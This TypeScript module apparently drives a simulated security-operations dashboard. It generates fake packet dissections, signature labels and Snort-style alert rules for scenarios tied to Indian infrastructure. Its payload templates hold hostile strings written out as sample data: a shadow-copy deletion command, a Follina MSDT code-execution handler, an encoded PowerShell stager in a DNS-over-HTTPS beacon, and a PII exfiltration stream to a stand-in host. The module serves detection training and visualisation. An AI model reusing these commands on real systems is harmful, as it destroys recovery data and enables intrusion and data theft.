import { GEO_HUB_MAP } from '../data/geoData';
import { ATTACK_SCENARIOS } from '../data/topology';
import type {
  IndianComplianceFramework,
  PayloadSignature,
  ScenarioId,
  SiemEvent,
} from '../types/soc';

export type ByteRegion = 'eth' | 'ip' | 'transport' | 'payload' | 'malicious' | 'benign';

export interface DissectedField {
  key: string;
  value: string;
  flag?: 'malicious' | 'warn' | 'ok';
}

export interface DissectedLayer {
  id: 'frame' | 'eth' | 'ip' | 'transport' | 'app';
  name: string;
  summary: string;
  range: [number, number];
  fields: DissectedField[];
}

export interface PacketHighlight {
  start: number;
  end: number;
  label: string;
  tone: 'malicious' | 'benign';
}

export interface PacketDissection {
  frameNumber: number;
  capturedAt: string;
  protocol: 'TCP' | 'UDP';
  appProtocol: string;
  srcIp: string;
  dstIp: string;
  srcPort: number;
  dstPort: number;
  srcGeo: string;
  dstGeo: string;
  asn: string;
  bytes: number[];
  regions: ByteRegion[];
  layers: DissectedLayer[];
  highlights: PacketHighlight[];
  verdict: 'MALICIOUS' | 'SUSPICIOUS' | 'BENIGN';
  signatureName: string;
  ruleText: string;
  confidence: number;
  mitreId: string;
  certInCategory: string;
  complianceTags: IndianComplianceFramework[];
}

interface PayloadTemplate {
  appProtocol: string;
  text: string;
  markers: Array<{ needle: string; label: string; tone?: 'malicious' | 'benign' }>;
  signatureName: string;
  sid: number;
  appFields: DissectedField[];
}

function hashString(input: string): number {
  let h = 2166136261;
  for (let i = 0; i < input.length; i++) {
    h ^= input.charCodeAt(i);
    h = Math.imul(h, 16777619);
  }
  return h >>> 0;
}

function ipToBytes(ip: string): number[] {
  const parts = ip.split('.').map((p) => Number.parseInt(p, 10));
  if (parts.length !== 4 || parts.some((p) => Number.isNaN(p))) return [103, 21, 58, 10];
  return parts.map((p) => Math.max(0, Math.min(255, p)));
}

function u16(n: number): number[] {
  return [(n >> 8) & 0xff, n & 0xff];
}

function u32(n: number): number[] {
  return [(n >>> 24) & 0xff, (n >>> 16) & 0xff, (n >>> 8) & 0xff, n & 0xff];
}

function ipv4Checksum(header: number[]): number {
  let sum = 0;
  for (let i = 0; i < header.length; i += 2) {
    sum += (header[i] << 8) + (header[i + 1] ?? 0);
  }
  while (sum >> 16) sum = (sum & 0xffff) + (sum >> 16);
  return ~sum & 0xffff;
}

function hex(n: number, width: number): string {
  return `0x${n.toString(16).padStart(width, '0')}`;
}

const PAYLOADS: Record<PayloadSignature, PayloadTemplate> = {
  'syn-flood': {
    appProtocol: 'Memcached / UDP Reflection -> UPI Ingress',
    text: '\x00\x01\x00\x00\x00\x01\x00\x00gets upi_req_1 upi_req_2 a b c d e f g h i j k l m n o p q r s t u v\r\n',
    markers: [
      {
        needle: 'gets upi_req_1 upi_req_2 a b c d e f g h i j k l m n o p q r s t u v',
        label: 'UDP amplification flood targeting IN-West (Mumbai) UPI/BFSI switch',
      },
    ],
    signatureName: 'CERT-IN / RBI DOS Volumetric Amplification Flood on UPI Ingress',
    sid: 2025401,
    appFields: [
      { key: 'Target Sector', value: 'IN-West (Mumbai) · UPI/BFSI Core' },
      { key: 'Command', value: 'gets (multi-key reflection)', flag: 'malicious' },
      { key: 'Amplification', value: '≈51,000× ingress surge (54.6 Gbps)', flag: 'malicious' },
    ],
  },
  'credential-spray': {
    appProtocol: 'HTTP/1.1 over TLS (OIDC Auth)',
    text:
      'POST /oauth2/v1/token HTTP/1.1\r\nHost: idp.in-north.sentinelcore.in\r\nUser-Agent: Mozilla/5.0 HeadlessChrome/121.0 python-requests/2.31\r\nX-Forwarded-For: 194.26.135.212\r\n\r\ngrant_type=password&username=svc-nciipc-sync%40gov.in&password=Sovereign2026%21&client_id=0oa9delhi_iam',
    markers: [
      {
        needle: 'HeadlessChrome/121.0 python-requests/2.31',
        label: 'Headless credential-stuffing bot signature',
      },
      {
        needle: 'grant_type=password&username=svc-nciipc-sync%40gov.in&password=Sovereign2026%21',
        label: 'Foreign-ASN ROPC credential spray against IN-North (Delhi NCR) IAM Vault',
      },
    ],
    signatureName: 'NCIIPC IAM Credential Stuffing — Foreign ASN ROPC Velocity Anomaly',
    sid: 9100110,
    appFields: [
      { key: 'Endpoint', value: 'POST /oauth2/v1/token (Delhi NCR)' },
      { key: 'Grant Type', value: 'password (ROPC)', flag: 'warn' },
      { key: 'Targeted Principal', value: 'svc-nciipc-sync@gov.in', flag: 'malicious' },
      { key: 'Velocity', value: '410 req/s from AS60781 proxy cluster', flag: 'malicious' },
    ],
  },
  'smb-psexec': {
    appProtocol: 'SMB2 / DCERPC (SCADA Jump Host)',
    text:
      '\x00\x00\x00\x9c\xfeSMB@\x00\x00\x00\x00\x00\x00\x00\x05\x00\x01\x00\\\\10.20.4.100\\ADMIN$\\SCADA_SYNC.exe\x00CreateServiceW PSEXESVC cmd.exe /c vssadmin delete shadows /all /quiet & wbadmin delete catalog -quiet',
    markers: [
      {
        needle: '\\\\10.20.4.100\\ADMIN$\\SCADA_SYNC.exe',
        label: 'Lateral SMBv3 admin-share drop into IN-East (Kolkata) Grid Runtime (T1021.002)',
      },
      {
        needle: 'vssadmin delete shadows /all /quiet',
        label: 'Shadow-copy inhibit recovery prior to SCADA encryption (T1490)',
      },
    ],
    signatureName: 'NCIIPC CII PsExec Lateral Movement + VSS Deletion on Grid Runtime',
    sid: 2024713,
    appFields: [
      { key: 'SMB Dialect', value: '3.1.1 (SMBGhost vector)', flag: 'warn' },
      { key: 'Tree Connect', value: '\\\\10.20.4.100\\ADMIN$', flag: 'malicious' },
      { key: 'RPC Operation', value: 'svcctl.CreateServiceW', flag: 'malicious' },
      { key: 'Command Line', value: 'vssadmin delete shadows /all /quiet', flag: 'malicious' },
    ],
  },
  'c2-exfil': {
    appProtocol: 'TLS 1.2 (Cross-Border TCP/9443)',
    text:
      '\x16\x03\x01\x02\x00\x01\x00\x01\xfc\x03\x03\x8e\x1a\x7f\x44 ClientHello \x00\x00\x00\x1b\x00\x19\x00\x00\x16offshore-kyc-sink.net\x00\x17\x03\x03\x40\x00 7z\xbc\xaf\x27\x1c\x00\x04 rbi_localized_upi_kyc_shard07.parquet.7z \xa9\x3d\xf1\x88',
    markers: [
      {
        needle: 'offshore-kyc-sink.net',
        label: 'Non-sovereign C2 sinkhole SNI (DPDP / RBI localization violation)',
      },
      {
        needle: '7z\xbc\xaf\x27\x1c\x00\x04 rbi_localized_upi_kyc_shard07.parquet.7z',
        label: 'Compressed localized UPI/KYC PII shard crossing Indian border',
      },
    ],
    signatureName: 'DPDP / RBI DATA-LOCALIZATION Cross-Border PII Exfiltration Stream',
    sid: 9100402,
    appFields: [
      { key: 'SNI', value: 'offshore-kyc-sink.net (AS4134)', flag: 'malicious' },
      { key: 'Regulatory Flag', value: 'RBI Data Localization & DPDP Sec.8 Breach', flag: 'malicious' },
      { key: 'Byte Ratio', value: 'Outbound Egress 44.2 : 1 Ingress', flag: 'malicious' },
      { key: 'Shannon Entropy', value: '7.97 bits/byte', flag: 'warn' },
    ],
  },
  'phishing-macro': {
    appProtocol: 'ESMTP Submission (TCP/587)',
    text:
      'MAIL FROM:<circulars@rbi-compliance-audit.ae>\r\nRCPT TO:<treasury-hyd@enterprise.in>\r\nSubject: URGENT: Mandatory RBI CSF Audit Annexure\r\nContent-Type: application/vnd.ms-word.document.macroEnabled.12; name="RBI_Compliance_Audit.docm"\r\n\r\n<oleObject Target="ms-msdt:/id PCWDiagnostic /skip force /param IT_BrowseForFile=$(Invoke-Expression)"/>',
    markers: [
      {
        needle: 'circulars@rbi-compliance-audit.ae',
        label: 'Spoofed regulatory domain failing DMARC alignment',
      },
      {
        needle: 'ms-msdt:/id PCWDiagnostic /skip force /param IT_BrowseForFile=$(Invoke-Expression',
        label: 'Follina MSDT code-execution payload (CVE-2022-30190)',
      },
    ],
    signatureName: 'CERT-IN PHISH Spoofed Regulatory Document with Follina MSDT Handler',
    sid: 2036726,
    appFields: [
      { key: 'Envelope From', value: 'circulars@rbi-compliance-audit.ae', flag: 'malicious' },
      { key: 'Attachment', value: 'RBI_Compliance_Audit.docm', flag: 'malicious' },
      { key: 'SPF / DKIM / DMARC', value: 'softfail / none / fail', flag: 'warn' },
      { key: 'Target Hub', value: 'IN-Central (Hyderabad) Treasury' },
    ],
  },
  'subsea-c2-beacon': {
    appProtocol: 'DNS-over-HTTPS / TLS 8443 C2',
    text:
      'POST /dns-query HTTP/1.1\r\nHost: doh-relay-sg.net:8443\r\nContent-Type: application/dns-message\r\nX-Subsea-Node: maa-edge-4c\r\n\r\n\xaa\xbb\x01\x00\x00\x01TXT c2-cmd.maa-dwdm-routes.b64.doh-relay-sg.net powershell -nop -e SQBFAFgAIABnAGUAdAAtAGIAZwBwAHIAbwB1AHQAZQBzAA==',
    markers: [
      {
        needle: 'TXT c2-cmd.maa-dwdm-routes.b64.doh-relay-sg.net',
        label: 'Covert DNS-over-HTTPS TXT tunnel across Chennai Subsea Gateway (T1071.004)',
      },
      {
        needle: 'powershell -nop -e SQBFAFgAIABnAGUAdAAtAGIAZwBwAHIAbwB1AHQAZQBzAA==',
        label: 'Encoded BGP/DWDM route enumeration stager',
      },
    ],
    signatureName: 'NCIIPC TELECOM Covert DoH C2 Beacon on Chennai Subsea Gateway',
    sid: 2046195,
    appFields: [
      { key: 'DoH Endpoint', value: 'POST doh-relay-sg.net:8443/dns-query', flag: 'malicious' },
      { key: 'Tunnel Record', value: 'TXT c2-cmd.maa-dwdm-routes…', flag: 'malicious' },
      { key: 'Beacon Jitter', value: '30 s ± 18% periodic callback', flag: 'warn' },
      { key: 'Gateway Hub', value: 'IN-Southeast (Chennai Subsea)' },
    ],
  },
  'benign-festive': {
    appProtocol: 'HTTP/2 over Mutual TLS 1.3 (UPI PSP)',
    text:
      'POST /upi/v2/ReqPay HTTP/2\r\n:authority: switch.in-west.npci-mesh.in\r\nx-psp-cert-verify: VALID_MTLS_NPCI_CA\r\nx-capacity-window: CHG-UPI-DIWALI-2026\r\nx-festival-peak: DIWALI_IPL_SURGE\r\n',
    markers: [
      {
        needle: 'x-psp-cert-verify: VALID_MTLS_NPCI_CA',
        label: 'Verified NPCI/PSP Mutual TLS 1.3 certificate chain',
        tone: 'benign',
      },
      {
        needle: 'x-capacity-window: CHG-UPI-DIWALI-2026',
        label: 'Matches approved RBI festive peak capacity change ticket',
        tone: 'benign',
      },
    ],
    signatureName: 'RBI / NPCI BASELINE Verified Festive UPI Peak Load (Allow-Listed)',
    sid: 9100001,
    appFields: [
      { key: 'UPI Endpoint', value: 'POST /upi/v2/ReqPay' },
      { key: 'PSP Mutual TLS', value: 'VALID_MTLS_NPCI_CA', flag: 'ok' },
      { key: 'Change Ticket', value: 'CHG-UPI-DIWALI-2026 (CERT-In Exempt)', flag: 'ok' },
    ],
  },
};

const AMBIENT_TEMPLATE: PayloadTemplate = {
  appProtocol: 'Sovereign mTLS 1.3 Heartbeat',
  text: '\x16\x03\x01\x00\xc8\x01\x00\x00\xc4\x03\x03 ClientHello \x00\x00\x00\x18\x00\x16\x00\x00\x15mesh.sentinelcore.in\x00\x2b\x00\x03\x02\x03\x04\x00\x10\x00\x05\x00\x03\x02h2',
  markers: [
    {
      needle: 'mesh.sentinelcore.in',
      label: 'SNI matches Indian Sovereign mTLS mesh allow-list',
      tone: 'benign',
    },
  ],
  signatureName: 'SENTINEL INDIA BASELINE Verified Sovereign mTLS 1.3 Session',
  sid: 9100000,
  appFields: [
    { key: 'SNI', value: 'mesh.sentinelcore.in', flag: 'ok' },
    { key: 'ALPN', value: 'h2 (Sovereign Backbone)' },
    { key: 'TLS Version', value: 'TLS 1.3 Mutual Auth', flag: 'ok' },
  ],
};

export function resolveEventSignature(event: SiemEvent): {
  scenarioId: ScenarioId | null;
  signature: PayloadSignature | null;
} {
  if (event.scenarioId && event.scenarioId in ATTACK_SCENARIOS) {
    return {
      scenarioId: event.scenarioId,
      signature: ATTACK_SCENARIOS[event.scenarioId].payloadSignature,
    };
  }
  const match = Object.values(ATTACK_SCENARIOS).find(
    (s) =>
      s.siemTemplates.some((t) => t.message === event.message) ||
      s.mitreId.startsWith(event.mitreId),
  );
  return match
    ? { scenarioId: match.id, signature: match.payloadSignature }
    : { scenarioId: null, signature: null };
}

export function dissectEvent(event: SiemEvent, frameNumber = 1): PacketDissection {
  const { scenarioId, signature } = resolveEventSignature(event);
  const scenario = scenarioId ? ATTACK_SCENARIOS[scenarioId] : null;
  const template = signature ? PAYLOADS[signature] : AMBIENT_TEMPLATE;
  const seed = hashString(event.id + event.sourceIp);

  const protocol: 'TCP' | 'UDP' = scenario?.protocol ?? 'TCP';
  const targetHub = GEO_HUB_MAP[event.targetHubId];
  const dstIp = targetHub?.ip ?? '103.21.58.10';
  const dstPort = scenario?.targetPort ?? 443;
  const srcPort =
    protocol === 'UDP' && signature === 'syn-flood' ? 11211 : 49152 + (seed % 16000);

  const payload = Array.from(template.text, (ch) => ch.charCodeAt(0) & 0xff);

  const eth = [
    0x00,
    0x1c,
    0x73,
    0x5e,
    0x9a,
    0x01,
    0x02,
    0x42,
    0xac,
    (seed >> 8) & 0xff,
    (seed >> 16) & 0xff,
    seed & 0xff,
    0x08,
    0x00,
  ];

  const transport =
    protocol === 'TCP'
      ? [
          ...u16(srcPort),
          ...u16(dstPort),
          ...u32(seed),
          ...u32((seed * 7) >>> 0),
          0x50,
          0x18,
          ...u16(64240),
          ...u16((seed >> 4) & 0xffff),
          0x00,
          0x00,
        ]
      : [...u16(srcPort), ...u16(dstPort), ...u16(8 + payload.length), ...u16((seed >> 3) & 0xffff)];

  const totalLength = 20 + transport.length + payload.length;
  const ttl = 42 + (seed % 76);
  const ipHeader = [
    0x45,
    0x00,
    ...u16(totalLength),
    ...u16((seed >> 12) & 0xffff),
    0x40,
    0x00,
    ttl,
    protocol === 'TCP' ? 6 : 17,
    0x00,
    0x00,
    ...ipToBytes(event.sourceIp),
    ...ipToBytes(dstIp),
  ];
  const checksum = ipv4Checksum(ipHeader);
  ipHeader[10] = (checksum >> 8) & 0xff;
  ipHeader[11] = checksum & 0xff;

  const bytes = [...eth, ...ipHeader, ...transport, ...payload];
  const ethEnd = eth.length;
  const ipEnd = ethEnd + ipHeader.length;
  const trEnd = ipEnd + transport.length;

  const regions: ByteRegion[] = bytes.map((_, i) =>
    i < ethEnd ? 'eth' : i < ipEnd ? 'ip' : i < trEnd ? 'transport' : 'payload',
  );

  const highlights: PacketHighlight[] = [];
  template.markers.forEach((m) => {
    const idx = template.text.indexOf(m.needle);
    if (idx < 0) return;
    const start = trEnd + idx;
    const end = start + m.needle.length;
    const tone = m.tone ?? 'malicious';
    for (let i = start; i < end; i++) regions[i] = tone;
    highlights.push({ start, end, label: m.label, tone });
  });

  const isBenign = !scenario || scenario.isFalsePositive;
  const verdict: PacketDissection['verdict'] = !scenario
    ? 'BENIGN'
    : scenario.isFalsePositive
      ? 'SUSPICIOUS'
      : 'MALICIOUS';

  const srcHub = GEO_HUB_MAP[event.sourceHubId];
  const srcGeo = `${event.sourceCity}, ${event.sourceCountryCode}${
    srcHub ? ` · ${srcHub.lat.toFixed(2)}°, ${srcHub.lon.toFixed(2)}°` : ''
  }`;
  const dstGeo = targetHub
    ? `${targetHub.name} · ${targetHub.lat.toFixed(2)}°N, ${targetHub.lon.toFixed(2)}°E`
    : event.targetHubName;

  const tcpFields: DissectedField[] =
    protocol === 'TCP'
      ? [
          { key: 'Source Port', value: String(srcPort) },
          { key: 'Destination Port', value: String(dstPort), flag: isBenign ? undefined : 'warn' },
          { key: 'Sequence Number', value: String(seed) },
          { key: 'Acknowledgment', value: String((seed * 7) >>> 0) },
          { key: 'Header Length', value: '20 bytes (5)' },
          { key: 'Flags', value: '0x018 (PSH, ACK)' },
          { key: 'Window', value: '64240' },
        ]
      : [
          {
            key: 'Source Port',
            value: `${srcPort}${srcPort === 11211 ? ' (memcache)' : ''}`,
            flag: srcPort === 11211 ? 'malicious' : undefined,
          },
          { key: 'Destination Port', value: String(dstPort) },
          { key: 'Length', value: String(8 + payload.length) },
        ];

  const layers: DissectedLayer[] = [
    {
      id: 'frame',
      name: `Frame ${frameNumber}`,
      summary: `${bytes.length} bytes on wire (${bytes.length * 8} bits)`,
      range: [0, bytes.length],
      fields: [
        { key: 'Arrival Time (IST)', value: event.timestamp },
        { key: 'Sovereign Tap Interface', value: `${targetHub?.shortName ?? 'in-west'}-nixi-tap0` },
        {
          key: 'Protocols in Frame',
          value: `eth:ethertype:ip:${protocol.toLowerCase()}:${template.appProtocol
            .split(' ')[0]
            .toLowerCase()}`,
        },
      ],
    },
    {
      id: 'eth',
      name: 'Ethernet II',
      summary: 'Src: 02:42:ac:… → Dst: 00:1c:73:5e:9a:01 (Arista_Sovereign_IX)',
      range: [0, ethEnd],
      fields: [
        { key: 'Destination', value: '00:1c:73:5e:9a:01' },
        {
          key: 'Source',
          value: `02:42:ac:${eth[9].toString(16).padStart(2, '0')}:${eth[10]
            .toString(16)
            .padStart(2, '0')}:${eth[11].toString(16).padStart(2, '0')}`,
        },
        { key: 'Type', value: 'IPv4 (0x0800)' },
      ],
    },
    {
      id: 'ip',
      name: 'Internet Protocol Version 4',
      summary: `Src: ${event.sourceIp} → Dst: ${dstIp}`,
      range: [ethEnd, ipEnd],
      fields: [
        { key: 'Version / IHL', value: '4 / 20 bytes' },
        { key: 'Total Length', value: String(totalLength) },
        { key: 'Flags', value: '0x40 (Don’t Fragment)' },
        { key: 'Time to Live', value: String(ttl), flag: ttl < 50 && !isBenign ? 'warn' : undefined },
        { key: 'Protocol', value: protocol === 'TCP' ? 'TCP (6)' : 'UDP (17)' },
        { key: 'Header Checksum', value: `${hex(checksum, 4)} [verified]`, flag: 'ok' },
        {
          key: 'Source Address',
          value: `${event.sourceIp} (${event.sourceAsn})`,
          flag: isBenign ? undefined : 'malicious',
        },
        { key: 'Destination Address', value: `${dstIp} (India Sovereign Hub)` },
        { key: 'GeoIP Source', value: srcGeo },
        { key: 'GeoIP Destination', value: dstGeo },
      ],
    },
    {
      id: 'transport',
      name: protocol === 'TCP' ? 'Transmission Control Protocol' : 'User Datagram Protocol',
      summary: `Src Port: ${srcPort} → Dst Port: ${dstPort}`,
      range: [ipEnd, trEnd],
      fields: tcpFields,
    },
    {
      id: 'app',
      name: template.appProtocol,
      summary: `${payload.length} bytes payload · ${highlights.length} signature match${
        highlights.length === 1 ? '' : 'es'
      }`,
      range: [trEnd, bytes.length],
      fields: template.appFields,
    },
  ];

  const mitreId = scenario ? scenario.mitreId : event.mitreId;
  const ruleText = `alert ${protocol.toLowerCase()} $EXTERNAL_NET any -> $INDIA_SOVEREIGN_NET ${dstPort} (msg:"${
    template.signatureName
  }"; flow:established,to_server; content:"${(template.markers[0]?.needle ?? '')
    .replace(/[^\x20-\x7e]/g, '.')
    .slice(0, 42)}"; classtype:${
    isBenign ? 'not-suspicious' : 'trojan-activity'
  }; sid:${template.sid}; rev:4; metadata:mitre ${mitreId}, jurisdiction IN_CERT_IN;)`;

  return {
    frameNumber,
    capturedAt: event.timestamp,
    protocol,
    appProtocol: template.appProtocol,
    srcIp: event.sourceIp,
    dstIp,
    srcPort,
    dstPort,
    srcGeo,
    dstGeo,
    asn: event.sourceAsn,
    bytes,
    regions,
    layers,
    highlights,
    verdict,
    signatureName: template.signatureName,
    ruleText,
    confidence: verdict === 'MALICIOUS' ? 98 : verdict === 'SUSPICIOUS' ? 64 : 99,
    mitreId,
    certInCategory: scenario?.certInCategory ?? 'Baseline Sovereign mTLS Telemetry',
    complianceTags: scenario?.complianceTags ?? ['CERT-In 6h Directive', 'DPDP Act 2023'],
  };
}

export function byteToPrintable(b: number): string {
  return b >= 0x20 && b <= 0x7e ? String.fromCharCode(b) : '·';
}
